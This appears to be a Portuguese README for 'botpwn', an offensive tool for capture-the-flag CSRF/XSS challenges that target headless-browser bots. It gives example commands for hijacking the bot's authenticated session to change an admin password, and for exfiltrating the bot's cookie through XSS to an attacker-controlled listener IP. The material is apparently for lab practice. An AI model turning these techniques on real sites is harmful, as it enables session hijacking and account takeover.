# botpwn — explorar desafios com "bot" (navegador headless)

Um desafio de CSRF/XSS com **bot** entrega o pior tipo de feedback: nenhum. Você
manda uma URL, um navegador headless (tipicamente **PhantomJS 1.9.8** nestes
desafios) a visita, some, e o único sinal é o efeito colateral no alvo. Cada
tentativa vira um chute caro.

`botpwn` instrumenta o payload: sobe um servidor que serve o HTML e coleta de
volta — por requisições de imagem (`new Image().src`) — o que o JS observou dentro
do navegador do bot. O resultado vem como uma tabela dizendo o que aconteceu.

Nasceu no **desafio 8 (CSRF)**, cujo achado central foi: a sessão do bot vivia em
`http://localhost`, **não** no IP pelo qual eu falava com o alvo. Todo payload
apontado para o IP falhava em silêncio. Descobrir a origem autenticada é o primeiro
passo, não um detalhe — e é o que o comando `origem` faz.

## Comandos

| comando | para que serve |
|---|---|
| `origem` | descobre em QUAL origem a sessão do bot está autenticada (o cookie de `http://localhost` não vai para `http://10.10.0.30`) |
| `csrf`   | dispara uma ação autenticada na sessão do bot e diz se funcionou (`-origem auto` detecta a origem antes) |
| `cookie` | coleta `document.cookie` exfiltrado por um XSS (session hijacking); imprime as variantes de injeção |
| `eco`    | só prova que o bot roda JS e por quanto tempo a página vive (marcadores em 0/1/3/6/10 s) |

Tudo em **ES5 puro** de propósito: PhantomJS 1.9.8 não tem `let/const`, arrow
function, `fetch` nem template literal.

## Exemplos

```bash
# 1) qual origem tem a sessão do bot?  (desafio 8)
botpwn origem -alvo http://10.10.0.30 \
   -vitima 'http://10.10.0.30/vitima/index.php?send=vitima' \
   -caminho '/index.php?action=home'

# 2) trocar a senha do admin usando a sessão do bot
botpwn csrf -alvo http://10.10.0.30 -origem http://localhost \
   -vitima 'http://10.10.0.30/vitima/index.php?send=vitima' \
   -acao '/?action=update' -dados 'email=admin%40admin.com&password=Hack3d123&submit=x'

# 3) roubar o cookie do bot via XSS (imprime o payload de injeção e escuta)
botpwn cookie -so-js -lhost 10.0.57.27 -p 9111

# 4) o bot roda JS?  por quanto tempo?
botpwn eco -alvo http://alvo -vitima 'http://alvo/report?url='
```

## Como funciona

- Sobe um HTTP na `tun0` (auto-detectada; ou `-b`/`-lhost`). Serve o payload em
  `/p.html` e responde um GIF 1×1 a qualquer outro caminho — os marcadores são
  `<img src=...>`, e um corpo HTML poluiria o console do bot.
- `aciona` entrega a URL do payload ao endpoint `-vitima` (POST por padrão, campo
  `-campo`, GET com `-metodo-vitima GET`). Sem `-vitima`, imprime a URL para você
  acionar à mão.
- O comando `origem` roda um XHR `withCredentials` contra cada origem candidata,
  compara o corpo contra um baseline sem sessão (e/ou a `-marca`, um regex de 1
  grupo que identifica quem está logado) e aponta a origem cujo corpo destoa.
- O comando `csrf` faz o XHR autenticado e, se o cross-origin for barrado, cai num
  form auto-submit num iframe (o cookie ainda vai). Reporta `sucesso` pela
  substring `-sucesso` no corpo.

## Flags principais

```
-alvo     URL base do alvo            -vitima  endpoint que entrega a URL ao bot
-campo    campo do form do vitima      -espera  tempo de coleta (padrão 25s)
-caminho  sonda autenticada (origem)   -marca   regex de 1 grupo p/ identificar o logado
-acao     caminho da ação (csrf)       -dados   corpo urlencoded (csrf)
-origem   origem da sessão | auto      -sucesso substring de sucesso no corpo
-p        porta local (9111)           -lhost   IP que o bot usa p/ me alcançar
-servir   não aciona o bot: só serve   -json    NDJSON em stdout (../EVENTOS.md)
```

## NDJSON (`-json`)

Emite `servidor`, `acionado`, `origem`, `achado`, `csrf`, `cookie`, `eco` conforme
o contrato em `../EVENTOS.md`. Sem a flag, imprime as tabelas legíveis de sempre.

## Limitações

- Depende de o bot conseguir alcançar a `tun0` (rede do desafio → seu IP).
- A leitura cross-origin do corpo (comando `origem`) só funciona porque o PhantomJS
  destes desafios roda com *web security* desligada; num Chromium headless moderno
  o corpo viria vazio, mas o efeito colateral do `csrf` ainda ocorre.
